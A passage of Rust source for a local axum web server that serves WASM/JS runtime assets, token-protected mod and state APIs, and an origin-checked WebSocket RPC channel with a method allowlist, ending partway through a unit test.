    let Some(js_code) = dev.previews.take_standalone_bundle(ticket) else {
        return (
            StatusCode::UNAUTHORIZED,
            [(header::CACHE_CONTROL, "no-store")],
            "expired or consumed preview bundle ticket",
        )
            .into_response();
    };
    Response::builder()
        .status(StatusCode::OK)
        .header(header::CONTENT_TYPE, "text/javascript; charset=utf-8")
        .header(header::CACHE_CONTROL, "no-store")
        .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
        .body(Body::from(js_code))
        .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response())
}

async fn serve_dev_preview_state(
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
    body: Body,
) -> Response {
    let Some(dev) = &state.dev else {
        return StatusCode::NOT_FOUND.into_response();
    };
    if !is_dev_loopback_host(&headers, &dev.addr) {
        return StatusCode::FORBIDDEN.into_response();
    }
    let Some(ticket) = query
        .get("ticket")
        .map(String::as_str)
        .filter(|t| is_valid_preview_ticket(t))
    else {
        return StatusCode::UNAUTHORIZED.into_response();
    };
    let Ok(bytes) = axum::body::to_bytes(body, 4096).await else {
        return StatusCode::BAD_REQUEST.into_response();
    };
    let Ok(val) = serde_json::from_slice::<serde_json::Value>(&bytes) else {
        return StatusCode::BAD_REQUEST.into_response();
    };
    let Some(preview_state) = val["state"].as_str() else {
        return StatusCode::BAD_REQUEST.into_response();
    };
    let error = val["error"].as_str().map(str::to_owned);
    if !dev
        .previews
        .receive_standalone_state(ticket, preview_state.to_owned(), error)
    {
        return StatusCode::UNAUTHORIZED.into_response();
    }
    StatusCode::NO_CONTENT.into_response()
}

async fn serve_dev_preview_cmd(
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Response {
    let Some(dev) = &state.dev else {
        return StatusCode::NOT_FOUND.into_response();
    };
    if !is_dev_loopback_host(&headers, &dev.addr) {
        return StatusCode::FORBIDDEN.into_response();
    }
    let Some(ticket) = query
        .get("ticket")
        .map(String::as_str)
        .filter(|t| is_valid_preview_ticket(t))
    else {
        return StatusCode::UNAUTHORIZED.into_response();
    };
    let Some(rx) = dev.previews.standalone_cmd_rx(ticket) else {
        return StatusCode::GONE.into_response();
    };
    let mut guard = rx.lock().await;
    match tokio::time::timeout(std::time::Duration::from_secs(35), guard.recv()).await {
        Ok(Some(cmd)) => Response::builder()
            .status(StatusCode::OK)
            .header(header::CONTENT_TYPE, "application/json; charset=utf-8")
            .header(header::CACHE_CONTROL, "no-store")
            .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
            .body(Body::from(cmd.to_string()))
            .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response()),
        Ok(None) => StatusCode::GONE.into_response(),
        Err(_) => StatusCode::NO_CONTENT.into_response(),
    }
}

/// 统一的官方 `nsh-platform-web` 运行时资产查找目录优先级：
/// 1. `--web-dir/nsh/`（开发覆盖）
/// 2. 可执行文件同级 `nsh/` 与 macOS `.app/Contents/Resources/nsh/`（默认安装目录 / Release 伴随分发）
/// 3. 当前工作目录 `./assets/web/nsh/`（本地源码构建目录）
/// 4. XDG `cache_dir/nsh-web/`（安装目录只读时的兼容回退）
pub(crate) fn nsh_runtime_search_dirs(cache_dir: &Path, web_dir: Option<&Path>) -> Vec<PathBuf> {
    let mut dirs = Vec::new();
    if let Some(d) = web_dir {
        dirs.push(d.join("nsh"));
    }
    if let Ok(exe) = std::env::current_exe() {
        if let Some(bin_dir) = exe.parent() {
            dirs.push(bin_dir.join("nsh"));
            if let Some(parent) = bin_dir.parent() {
                dirs.push(parent.join("Resources").join("nsh"));
            }
        }
    }
    dirs.push(PathBuf::from("assets/web/nsh"));
    dirs.push(cache_dir.join("nsh-web"));
    dirs
}

fn web_runtime_missing_response() -> Response {
    if runtime_builder::is_runtime_building() {
        return (
            StatusCode::SERVICE_UNAVAILABLE,
            [
                (header::CONTENT_TYPE, "text/plain; charset=utf-8"),
                (header::ACCESS_CONTROL_ALLOW_ORIGIN, "*"),
                (header::RETRY_AFTER, "3"),
            ],
            "ewe web runtime (nsh.wasm) is building automatically in the background; retrying shortly...",
        )
            .into_response();
    }
    let detail = runtime_builder::last_build_error()
        .map(|e| format!("nsh-platform-web runtime auto-build failed: {e}"))
        .unwrap_or_else(|| {
            "nsh-platform-web runtime (nsh.wasm.gz / nsh.js) is unavailable.".to_string()
        });
    (
        StatusCode::SERVICE_UNAVAILABLE,
        [
            (header::CONTENT_TYPE, "text/plain; charset=utf-8"),
            (header::ACCESS_CONTROL_ALLOW_ORIGIN, "*"),
        ],
        detail,
    )
        .into_response()
}

async fn serve_nsh_wasm(State(state): State<WebState>, headers: HeaderMap) -> Response {
    let accepts_gzip = headers
        .get(header::ACCEPT_ENCODING)
        .and_then(|v| v.to_str().ok())
        .is_some_and(|v| v.to_ascii_lowercase().contains("gzip"));

    for base in nsh_runtime_search_dirs(&state.ctx.cache_dir, state.web_dir.as_deref()) {
        let raw_path = base.join("nsh.wasm");
        if let Ok(bytes) = fs::read(&raw_path) {
            return Response::builder()
                .status(StatusCode::OK)
                .header(header::CONTENT_TYPE, "application/wasm")
                .header(header::CACHE_CONTROL, "public, max-age=86400")
                .header(header::ACCESS_CONTROL_ALLOW_ORIGIN, "*")
                .body(Body::from(bytes))
                .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response());
        }
        let gz_path = base.join("nsh.wasm.gz");
        if let Ok(gz_bytes) = fs::read(&gz_path) {
            return serve_gzipped_wasm(gz_bytes, accepts_gzip);
        }
    }

    #[cfg(feature = "embed-web-wasm")]
    {
        serve_gzipped_wasm(EMBEDDED_NSH_WASM_GZ.to_vec(), accepts_gzip)
    }
    #[cfg(not(feature = "embed-web-wasm"))]
    {
        web_runtime_missing_response()
    }
}

fn serve_gzipped_wasm(gz_bytes: Vec<u8>, accepts_gzip: bool) -> Response {
    if accepts_gzip {
        return Response::builder()
            .status(StatusCode::OK)
            .header(header::CONTENT_TYPE, "application/wasm")
            .header(header::CONTENT_ENCODING, "gzip")
            .header(header::VARY, "Accept-Encoding")
            .header(header::CACHE_CONTROL, "public, max-age=86400")
            .header(header::ACCESS_CONTROL_ALLOW_ORIGIN, "*")
            .body(Body::from(gz_bytes))
            .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response());
    }
    let mut decoder = GzDecoder::new(gz_bytes.as_slice());
    let mut raw = Vec::new();
    if decoder.read_to_end(&mut raw).is_err() {
        return StatusCode::INTERNAL_SERVER_ERROR.into_response();
    }
    Response::builder()
        .status(StatusCode::OK)
        .header(header::CONTENT_TYPE, "application/wasm")
        .header(header::VARY, "Accept-Encoding")
        .header(header::CACHE_CONTROL, "public, max-age=86400")
        .header(header::ACCESS_CONTROL_ALLOW_ORIGIN, "*")
        .body(Body::from(raw))
        .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response())
}

fn read_nsh_asset_with_fallback(
    state: &WebState,
    rel_under_nsh: &str,
    embedded: Option<&'static str>,
) -> Option<String> {
    for base in nsh_runtime_search_dirs(&state.ctx.cache_dir, state.web_dir.as_deref()) {
        if let Ok(content) = fs::read_to_string(base.join(rel_under_nsh)) {
            return Some(content);
        }
    }
    embedded.map(str::to_string)
}

async fn serve_nsh_js(State(state): State<WebState>) -> Response {
    #[cfg(feature = "embed-web-wasm")]
    let embedded = Some(EMBEDDED_NSH_JS);
    #[cfg(not(feature = "embed-web-wasm"))]
    let embedded = None;

    match read_nsh_asset_with_fallback(&state, "nsh.js", embedded) {
        Some(content) => public_js_response(content),
        None => web_runtime_missing_response(),
    }
}

async fn serve_nsh_browser_js(
    State(state): State<WebState>,
    AxumPath(file): AxumPath<String>,
) -> Response {
    if !runtime_builder::OFFICIAL_BROWSER_JS_FILES.contains(&file.as_str()) {
        return StatusCode::NOT_FOUND.into_response();
    }

    #[cfg(feature = "embed-web-wasm")]
    let embedded = match file.as_str() {
        "runtime.js" => Some(EMBEDDED_NSH_BROWSER_RUNTIME_JS),
        "bootstrap.js" => Some(EMBEDDED_NSH_BROWSER_BOOTSTRAP_JS),
        "page.js" => Some(EMBEDDED_NSH_BROWSER_PAGE_JS),
        "realm.js" => Some(EMBEDDED_NSH_BROWSER_REALM_JS),
        "loader.js" => Some(EMBEDDED_NSH_BROWSER_LOADER_JS),
        "web-bridge.js" => Some(EMBEDDED_NSH_BROWSER_WEB_BRIDGE_JS),
        _ => None,
    };
    #[cfg(not(feature = "embed-web-wasm"))]
    let embedded = None;

    let rel = format!("browser/{file}");
    match read_nsh_asset_with_fallback(&state, &rel, embedded) {
        Some(content) => public_js_response(content),
        None => web_runtime_missing_response(),
    }
}

async fn api_health() -> Json<Value> {
    Json(json!({ "ok": true, "service": "ewe-web" }))
}

async fn api_mods_list(
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Response {
    if !is_request_host_allowed(&state, &headers) {
        return StatusCode::FORBIDDEN.into_response();
    }
    if !is_authorized(state.required_token.as_deref(), &headers, &query) {
        return unauthorized_response();
    }
    let items = state.mods.list_summaries().await;
    Json(json!({ "ok": true, "mods": items })).into_response()
}

async fn api_mod_bundle(
    State(state): State<WebState>,
    AxumPath(key): AxumPath<String>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Response {
    if !is_request_host_allowed(&state, &headers) {
        return StatusCode::FORBIDDEN.into_response();
    }
    if !is_authorized(state.required_token.as_deref(), &headers, &query) {
        return unauthorized_response();
    }
    match state.mods.get_or_compile(&key).await {
        Ok(bundle) => {
            let etag = format!("\"{}\"", bundle.fingerprint);
            if headers
                .get(header::IF_NONE_MATCH)
                .and_then(|v| v.to_str().ok())
                == Some(etag.as_str())
            {
                return StatusCode::NOT_MODIFIED.into_response();
            }
            let mut resp = Json(json!({
                "ok": true,
                "key": bundle.key,
                "modId": bundle.mod_id,
                "name": bundle.name,
                "version": bundle.version,
                "fingerprint": bundle.fingerprint,
                "revision": bundle.revision,
                "declaredCaps": bundle.declared_caps,
                "allowedMethods": bundle.allowed_methods,
                "agentScope": if uses_redacted_agent_projection(&bundle.allowed_methods) {
                    "count_only"
                } else if is_host_method_allowed(host_methods::AGENT_ACTIVE_GET, &bundle.allowed_methods) {
                    "full"
                } else {
                    "none"
                },
                "jsCode": bundle.js_code,
            }))
            .into_response();
            if let Ok(val) = HeaderValue::from_str(&etag) {
                resp.headers_mut().insert(header::ETAG, val);
            }
            resp.headers_mut()
                .insert(header::CACHE_CONTROL, HeaderValue::from_static("no-cache"));
            resp
        }
        Err(err) => (
            StatusCode::BAD_REQUEST,
            Json(json!({ "ok": false, "error": err.to_string() })),
        )
            .into_response(),
    }
}

async fn api_state(
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Response {
    if !is_request_host_allowed(&state, &headers) {
        return StatusCode::FORBIDDEN.into_response();
    }
    if !is_authorized(state.required_token.as_deref(), &headers, &query) {
        return unauthorized_response();
    }
    let (snap, theme, settings, keys, layout, authored_layout) = {
        let guard = state.ctx.shell.lock().unwrap();
        (
            guard.snapshot(),
            guard.resolve_theme(),
            guard.settings.clone(),
            guard.keys.clone(),
            guard.effective_layout(),
            guard.active_layout().clone(),
        )
    };
    let connection = state.ctx.connection.lock().unwrap().clone();
    let agent_profiles = state.ctx.agent_profiles.lock().unwrap().clone();
    let terminals = state.ctx.terminals.lock().unwrap().list();
    Json(json!({
        "state": snap,
        "theme": theme,
        "settings": settings,
        "keys": keys,
        "layout": layout,
        "authored_layout": authored_layout,
        "connection": connection,
        "agent_profiles": agent_profiles,
        "terminals": terminals,
        "methods": state.ctx.registry.method_names(),
    }))
    .into_response()
}

async fn api_command(
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
    Json(cmd): Json<CommandInvocation>,
) -> Response {
    if !is_request_host_allowed(&state, &headers) {
        return StatusCode::FORBIDDEN.into_response();
    }
    if !is_authorized(state.required_token.as_deref(), &headers, &query) {
        return unauthorized_response();
    }
    match state
        .ctx
        .registry
        .call(host_methods::COMMAND_RUN, json!(cmd))
        .await
    {
        Ok(val) => (StatusCode::OK, Json(json!({ "ok": true, "data": val }))).into_response(),
        Err(err) => (
            StatusCode::BAD_REQUEST,
            Json(json!({ "ok": false, "error": err.to_string() })),
        )
            .into_response(),
    }
}

async fn api_update_layout(
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
    Json(body): Json<UpdateLayoutRequest>,
) -> Response {
    if !is_request_host_allowed(&state, &headers) {
        return StatusCode::FORBIDDEN.into_response();
    }
    if !is_authorized(state.required_token.as_deref(), &headers, &query) {
        return unauthorized_response();
    }
    let res = state.ctx.shell.lock().unwrap().apply_layout_json(&body.raw);
    state.ctx.notify_state_changed();
    match res {
        Ok(()) => (StatusCode::OK, Json(json!({ "ok": true }))).into_response(),
        Err(err) => (
            StatusCode::BAD_REQUEST,
            Json(json!({ "ok": false, "error": err.to_string() })),
        )
            .into_response(),
    }
}

async fn ws_handler(
    ws: WebSocketUpgrade,
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Response {
    if !is_request_host_allowed(&state, &headers) {
        return StatusCode::FORBIDDEN.into_response();
    }
    if !is_authorized(state.required_token.as_deref(), &headers, &query) {
        return unauthorized_response();
    }
    // 无条件校验 Origin 与 Host 同源，防止跨站 WebSocket 劫持 (CSWSH) 和沙箱 iframe (Origin: null) 越权直连。
    let host = headers
        .get(header::HOST)
        .and_then(|v| v.to_str().ok())
        .unwrap_or_default();
    let origin = headers.get(header::ORIGIN).and_then(|v| v.to_str().ok());
    let origin_ok = if state.dev.is_some() {
        origin == Some(format!("http://{host}").as_str())
    } else {
        origin == Some(format!("http://{host}").as_str())
            || origin == Some(format!("https://{host}").as_str())
    };
    if host.is_empty() || !origin_ok {
        return StatusCode::FORBIDDEN.into_response();
    }
    ws.max_message_size(2 * 1024 * 1024)
        .max_frame_size(1024 * 1024)
        .on_upgrade(move |socket| handle_ws(socket, state))
}

struct WebView {
    id: String,
    obs: Arc<Mutex<Observations>>,
    previews: Arc<PreviewHub>,
}

impl Drop for WebView {
    fn drop(&mut self) {
        self.obs.lock().unwrap().disconnect(&self.id);
        self.previews.disconnect_view(&self.id);
    }
}

async fn handle_ws(mut socket: WebSocket, state: WebState) {
    let mut preview_rx: Option<tokio::sync::mpsc::Receiver<String>> = None;
    let view = state.dev.as_ref().map(|dev| {
        let id = ulid::Ulid::new().to_string();
        dev.obs.lock().unwrap().connect(&id);
        preview_rx = Some(dev.previews.register_view(&id));
        WebView {
            id,
            obs: dev.obs.clone(),
            previews: dev.previews.clone(),
        }
    });
    if let Some(view) = &view {
        let hello = json!({"type":"ewe:dev:view","viewId":view.id});
        if socket
            .send(Message::Text(hello.to_string().into()))
            .await
            .is_err()
        {
            return;
        }
    }
    let mut state_rx = state.ctx.state_tx.subscribe();
    let mut mod_rx = state.mods.subscribe_reload();
    let mut runtime_ready_rx = state.runtime_ready_tx.subscribe();
    let (reply_tx, mut reply_rx) = tokio::sync::mpsc::channel::<String>(32);
    let rpc_sem = Arc::new(tokio::sync::Semaphore::new(16));
    let mut conn_viewport_width: Option<f32> = None;
    let mut sync_cursor = WebEventCursor::default();

    if send_dirty_state(
        &mut socket,
        &state.gateway,
        conn_viewport_width,
        &mut sync_cursor,
    )
    .await
    .is_err()
    {
        return;
    }

    loop {
        tokio::select! {
            Some(reply_text) = reply_rx.recv() => {
                if socket.send(Message::Text(reply_text.into())).await.is_err() {
                    break;
                }
            }
            changed = state_rx.recv() => {
                match changed {
                    Ok(()) | Err(tokio::sync::broadcast::error::RecvError::Lagged(_)) => {
                        // 合并同批次突发状态通知，只下发真正变更的脏事件。
                        while state_rx.try_recv().is_ok() {}
                        if send_dirty_state(
                            &mut socket,
                            &state.gateway,
                            conn_viewport_width,
                            &mut sync_cursor,
                        )
                        .await
                        .is_err()
                        {
                            break;
                        }
                    }
                    Err(tokio::sync::broadcast::error::RecvError::Closed) => break,
                }
            }
            reloaded = mod_rx.recv() => {
                match reloaded {
                    Ok(ev) => {
                        let frame = json!({
                            "type": "nsh:host:event",
                            "name": host_events::MOD_RELOADED,
                            "payload": ev,
                        });
                        if socket.send(Message::Text(frame.to_string().into())).await.is_err() {
                            break;
                        }
                    }
                    Err(tokio::sync::broadcast::error::RecvError::Lagged(_)) => {}
                    Err(tokio::sync::broadcast::error::RecvError::Closed) => {}
                }
            }
            ready = runtime_ready_rx.recv() => {
                if ready.is_ok() {
                    let frame = json!({
                        "type": "nsh:host:event",
                        "name": host_events::WEB_RUNTIME_READY,
                        "payload": json!({ "ready": true }),
                    });
                    if socket.send(Message::Text(frame.to_string().into())).await.is_err() {
                        break;
                    }
                }
            }
            preview_msg = async {
                match &mut preview_rx {
                    Some(rx) => rx.recv().await,
                    None => std::future::pending().await,
                }
            } => {
                if let Some(text) = preview_msg {
                    if socket.send(Message::Text(text.into())).await.is_err() {
                        break;
                    }
                }
            }
            incoming = socket.recv() => {
                match incoming {
                    Some(Ok(Message::Text(text))) => {
                        if let Some(view) = &view && text.len() <= 4096
                            && let Ok(receipt) = serde_json::from_str::<PreviewReceipt>(&text)
                            && view.previews.receive_receipt(&view.id, receipt)
                        {
                            continue;
                        }
                        if let Some(view) = &view && text.len() <= 131_072
                            && let Ok(reply) = serde_json::from_str::<PreviewUiReply>(&text)
                            && view.previews.receive_ui_reply(&view.id, reply)
                        {
                            continue;
                        }
                        if text.len() <= 512
                            && let Ok(val) = serde_json::from_str::<Value>(&text)
                            && val.get("type").and_then(Value::as_str) == Some("ewe:shell:viewport")
                            && let Some(width) = val.get("width").and_then(Value::as_f64)
                            && width.is_finite()
                            && width >= 320.0
                        {
                            let w = width as f32;
                            if conn_viewport_width.is_none_or(|prev| (prev - w).abs() > 1.0) {
                                conn_viewport_width = Some(w);
                                if send_dirty_state(
                                    &mut socket,
                                    &state.gateway,
                                    conn_viewport_width,
                                    &mut sync_cursor,
                                )
                                .await
                                .is_err()
                                {
                                    break;
                                }
                            }
                            continue;
                        }
                        if let Some(view) = &view && text.len() <= 4096
                            && let Ok(slot) = serde_json::from_str::<Slot>(&text) {
                            let key = {
                                let shell = state.ctx.shell.lock().unwrap();
                                block_path(&shell.effective_layout_for_viewport(conn_viewport_width).root, &slot.block_id)
                                    .map(|(key, _)| key)
                            };
                            if key.as_ref() == Some(&slot.mod_key) {
                                view.obs.lock().unwrap().receive(&view.id, slot);
                            }
                            continue;
                        }
                        if let Ok(req) = serde_json::from_str::<WsCallFrame>(&text) {
                            let state = state.clone();
                            let reply_tx = reply_tx.clone();
                            let rpc_sem = Arc::clone(&rpc_sem);
                            let obs_info = view.as_ref().map(|v| (v.id.clone(), v.obs.clone()));
                            let viewport_for_call = conn_viewport_width;
                            tokio::spawn(async move {
                                let Ok(_permit) = rpc_sem.acquire_owned().await else {
                                    return;
                                };
                                let started = obs_info.as_ref().map(|_| Instant::now());
                                let (reply, outcome) = dispatch_ws_call(&state, &req).await;
                                if let (Some((view_id, obs)), Some(started)) = (obs_info, started) {
                                    let authored = req
                                        .copy_id
                                        .as_deref()
                                        .filter(|s| !s.is_empty())
                                        .and_then(|block| {
                                            let shell = state.ctx.shell.lock().unwrap();
                                            block_path(
                                                &shell.effective_layout_for_viewport(viewport_for_call).root,
                                                block,
                                            )
                                            .map(|(key, _)| key)
                                        });
                                    record_ws_call(
                                        authored.as_deref(),
                                        &obs,
                                        &view_id,
                                        &req,
                                        outcome,
                                        started.elapsed(),
                                    );
                                }
                                let _ = reply_tx.send(reply.to_string()).await;
                            });
                        }
                    }
                    Some(Ok(Message::Close(_))) | None => break,
                    Some(Ok(_)) => {}
                    Some(Err(_)) => break,
                }
            }
        }
    }
}

async fn send_dirty_state(
    socket: &mut WebSocket,
    gateway: &ModSessionGateway,
    viewport_width: Option<f32>,
    cursor: &mut WebEventCursor,
) -> Result<(), axum::Error> {
    for (name, payload) in gateway.dirty_web_events(cursor, viewport_width) {
        let frame = json!({
            "type": "nsh:host:event",
            "name": name,
            "payload": payload,
        });
        socket.send(Message::Text(frame.to_string().into())).await?;
    }
    Ok(())
}

fn record_ws_call(
    authored: Option<&str>,
    obs: &Mutex<Observations>,
    view_id: &str,
    req: &WsCallFrame,
    outcome: HostCallOutcome,
    elapsed: Duration,
) -> bool {
    let (Some(block), Some(key)) = (
        req.copy_id.as_deref().filter(|s| !s.is_empty()),
        req.mod_key.as_deref().filter(|s| !s.is_empty()),
    ) else {
        return false;
    };
    if authored != Some(key) {
        return false;
    }
    let elapsed_ms = elapsed.as_millis().min(u64::MAX as u128) as u64;
    obs.lock()
        .unwrap()
        .host_call(view_id, block, key, &req.method, outcome, elapsed_ms)
}

/// 可信顶层 Web 外壳（`mod_key: None`，已通过 `ws_handler` 的 Host/鉴权/同源校验，
/// 沙箱 Mod iframe 因 `Origin: null` 无法直连 `/ws`）允许直接调用的宿主方法白名单。
/// 与 Desktop 顶栏 (`desktop/renderer.rs`) 所需能力对齐，不包含 `v1.terminal.*`、
/// `v1.agent.send`、`v1.agent.active.get`、`v1.devtools.panel.get` 等其他特权方法。
const WEB_SHELL_ALLOWED_METHODS: &[&str] = &[
    host_methods::COMMAND_RUN,
    host_methods::WORKSPACE_MODE_GET,
    host_methods::WORKSPACE_MODE_SET,
    host_methods::WORKSPACE_DETAILS_SET,
    host_methods::WORKSPACE_DETAILS_TOGGLE,
    host_methods::WORKSPACE_PANELS_LIST,
    host_methods::WORKSPACE_PANEL_OPEN,
    host_methods::WORKSPACE_PANEL_EXPAND,
    host_methods::WORKSPACE_PANEL_CLOSE,
    host_methods::WORKSPACE_HISTORY_GO,
    host_methods::AGENT_ACTIVE_SET,
    host_methods::AGENT_UPDATE,
    host_methods::AGENT_DELETE,
];

async fn dispatch_ws_call(state: &WebState, req: &WsCallFrame) -> (Value, HostCallOutcome) {
    // 无 mod_key 的顶层 Web 外壳仅允许 WEB_SHELL_ALLOWED_METHODS 白名单，空字符串 mod_key 一律拒绝。
    let allowed_methods: Vec<String> = match req.mod_key.as_deref() {
        Some(raw) if raw.trim().is_empty() => {
            return (
                json!({
                    "type": "nsh:host:reply",
                    "callId": req.call_id,
                    "ok": false,
                    "error": "ERR_ACCESS_DENIED: empty modKey is not allowed",
                }),
                HostCallOutcome::Denied,
            );
        }
        Some(mod_key) => match state.mods.allowed_methods_for(mod_key).await {
            Ok(allowed) => allowed,
            Err(err) => {
                return (
                    json!({
                        "type": "nsh:host:reply",
                        "callId": req.call_id,
                        "ok": false,
                        "error": err.to_string(),
                    }),
                    HostCallOutcome::Failed,
                );
            }
        },
        None => WEB_SHELL_ALLOWED_METHODS
            .iter()
            .map(|method| (*method).to_string())
            .collect(),
    };

    let copy_key = req
        .copy_id
        .as_deref()
        .or(req.mod_key.as_deref())
        .unwrap_or("web-shell");
    let (res, outcome) = state
        .gateway
        .dispatch_call(GatewayCallRequest {
            method: &req.method,
            data: req.data.clone(),
            mod_key: req.mod_key.as_deref(),
            copy_id: CopyId(fnv1a64(copy_key.as_bytes())),
            copy_key,
            allowed_methods: &allowed_methods,
            copy_storage: None,
        })
        .await;
    match res {
        Ok(data) => (
            json!({
                "type": "nsh:host:reply",
                "callId": req.call_id,
                "ok": true,
                "data": data,
            }),
            outcome,
        ),
        Err(error) => (
            json!({
                "type": "nsh:host:reply",
                "callId": req.call_id,
                "ok": false,
                "error": error,
            }),
            outcome,
        ),
    }
}

fn web_devtools_panel_snapshot(
    ctx: &PlatformContext,
    shared: Option<&ewe_devtools::SharedDevTools>,
) -> Value {
    if let Some(shared) = shared {
        return shared.panel_snapshot();
    }
    let (active, available, has_error, last_error, authored, effective) = {
        let shell = ctx.shell.lock().unwrap();
        let mut names: Vec<String> = shell.layouts.keys().cloned().collect();
        names.sort();
        (
            shell.active_layout_name.clone(),
            names,
            shell.last_error.is_some(),
            shell.last_error.clone(),
            shell.active_layout().root.clone(),
            shell.effective_layout().root.clone(),
        )
    };
    let absolute = |path: &Path| std::path::absolute(path).ok();
    json!({
        "enabled": false,
        "runtime": {
            "instanceId": Value::Null,
            "hostPlatform": "web",
            "mode": if ctx.dev_defaults { "defaults" } else { "user" },
            "version": env!("CARGO_PKG_VERSION"),
            "views": [],
            "modules": ctx.registry.module_names(),
            "registeredHostMethodsCount": ctx.registry.method_names().len(),
            "paths": {
                "config": absolute(&ctx.config_dir),
                "mods": absolute(&ctx.user_mods_dir),
                "frame": absolute(&ctx.user_frame_dir),
                "sdk": absolute(&ctx.config_dir.join("ewe.d.ts")),
            },
        },
        "mods": [],
        "layout": {
            "active": active,
            "available": available,
            "hasError": has_error,
            "lastError": last_error,
            "authored": authored,
            "effective": effective,
        },
        "console": {
            "diagnostics": [],
            "events": [],
            "totalDiagnostics": 0,
            "totalEvents": 0,
        },
        "previews": [],
        "tests": [],
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn call_frame(method: &str, mod_key: Option<&str>, copy_id: Option<&str>) -> WsCallFrame {
        WsCallFrame {
            call_id: "secret-call-id".into(),
            method: method.into(),
            data: json!({ "secret": "do-not-log" }),
            mod_key: mod_key.map(str::to_owned),
            copy_id: copy_id.map(str::to_owned),
        }
    }

    #[test]
    fn ws_call_summary_requires_matching_observed_slot_and_sanitizes_fields() {
        let obs = Mutex::new(Observations::new(
            "inst".into(),
            vec![host_methods::AGENT_ACTIVE_GET.into()],
        ));
        {
            let mut guard = obs.lock().unwrap();
            guard.connect("v1");
            let rev = guard.source("panel", "fp1");
            assert!(guard.built("panel", &rev, "1.0"));
            let loading: Slot = serde_json::from_value(json!({
                "type": "ewe:dev:slot", "viewId": "v1", "blockId": "toolbox",
                "modKey": "panel", "revision": rev, "loadId": 1, "state": "loading",
                "width": 240, "height": 600, "visible": true,
            }))
            .unwrap();
            guard.receive("v1", loading);
        }

        // 未绑定槽位、布局不匹配、或非观察视图均不记录
        assert!(!record_ws_call(
            Some("panel"),
            &obs,
            "v1",
            &call_frame(host_methods::STATE_GET, None, Some("toolbox")),
            HostCallOutcome::Ok,
            Duration::from_millis(2),
        ));
        assert!(!record_ws_call(
            Some("other"),
            &obs,
            "v1",
            &call_frame(
                host_methods::STATE_GET,
                Some("panel"),
                Some("toolbox")
            ),
            HostCallOutcome::Ok,
            Duration::from_millis(2),
        ));
        assert!(!record_ws_call(
            Some("panel"),
            &obs,
            "v2",
            &call_frame(
                host_methods::STATE_GET,
                Some("panel"),
                Some("toolbox")
            ),
            HostCallOutcome::Ok,
            Duration::from_millis(2),
        ));

        // 匹配已观察槽位时记录已知方法、结果与耗时，不泄露参数或 callId
        assert!(record_ws_call(
            Some("panel"),
            &obs,
            "v1",
            &call_frame(
                host_methods::AGENT_ACTIVE_GET,
                Some("panel"),
                Some("toolbox"),
            ),
            HostCallOutcome::Ok,
            Duration::from_millis(9),
        ));
        assert!(record_ws_call(
            Some("panel"),
            &obs,
            "v1",
            &call_frame("v1.unlisted.secret", Some("panel"), Some("toolbox")),
            HostCallOutcome::Denied,
            Duration::from_millis(1),
        ));

        let page = obs
            .lock()
            .unwrap()
            .events("v1", "toolbox", "panel", 0);
        let calls: Vec<&Value> = page["items"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|e| e["kind"] == "host.call")
            .collect();
        assert_eq!(calls.len(), 2);
        assert_eq!(calls[0]["method"], host_methods::AGENT_ACTIVE_GET);
        assert_eq!(calls[0]["allowed"], true);
        assert_eq!(calls[0]["status"], "ok");
        assert_eq!(calls[0]["elapsedMs"], 9);
        assert_eq!(calls[1]["method"], "unknown");
        assert_eq!(calls[1]["allowed"], false);
        assert_eq!(calls[1]["status"], "denied");
        let serialized = page.to_string();
        assert!(!serialized.contains("do-not-log"));
        assert!(!serialized.contains("secret-call-id"));
        assert!(!serialized.contains("v1.unlisted.secret"));
    }

    #[tokio::test]
    async fn devtools_panel_rpc_is_restricted_to_builtin_frame() {
        use ewe_core::{
            agent::AgentManager,
            bot::BotStore,
            bridge::{BridgeMode, ConnectionSnapshot},
            copy_store::CopyCommandRouter,
            host::HostRegistry,
            project::ProjectStore,
            snapshot::LiveSnapshotStore,
            terminal::TerminalManager,
        };
        use ewe_shell::{engine::ShellEngine, paths::EwePaths};

        let root =
            std::env::temp_dir().join(format!("ewe-web-devtools-panel-test-{}", ulid::Ulid::new()));
        let config_dir = root.join("config");
        let data_dir = root.join("data");
        let state_dir = root.join("state");
        let cache_dir = root.join("cache");
        let defaults_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("..")
            .join("defaults");
        fs::create_dir_all(config_dir.join("layouts")).unwrap();
        fs::create_dir_all(&data_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();
        fs::create_dir_all(&cache_dir).unwrap();
        fs::write(
            config_dir.join("layouts/main.json"),
            include_str!("../../../../defaults/layouts/main.json"),
        )
        .unwrap();

        let paths = EwePaths {
            config_dir: config_dir.clone(),
            data_dir: data_dir.clone(),
            state_dir: state_dir.clone(),
            cache_dir: cache_dir.clone(),
        };
        let snapshots = Arc::new(Mutex::new(LiveSnapshotStore::new()));
        let shell = Arc::new(Mutex::new(
            ShellEngine::load_from_paths(
                &config_dir,
                &state_dir,
                &defaults_dir.join("frame"),
                snapshots.clone(),
            )
            .unwrap(),
        ));
        let (state_tx, _) = tokio::sync::broadcast::channel(8);
        let ctx = PlatformContext {
            shell,
            snapshots,
            command_router: Arc::new(Mutex::new(CopyCommandRouter::new())),
            projects: Arc::new(Mutex::new(ProjectStore::new())),
            bots: Arc::new(Mutex::new(BotStore::new())),
            trust: Arc::new(Mutex::new(ewe_core::trust::ProjectTrustStore::new())),
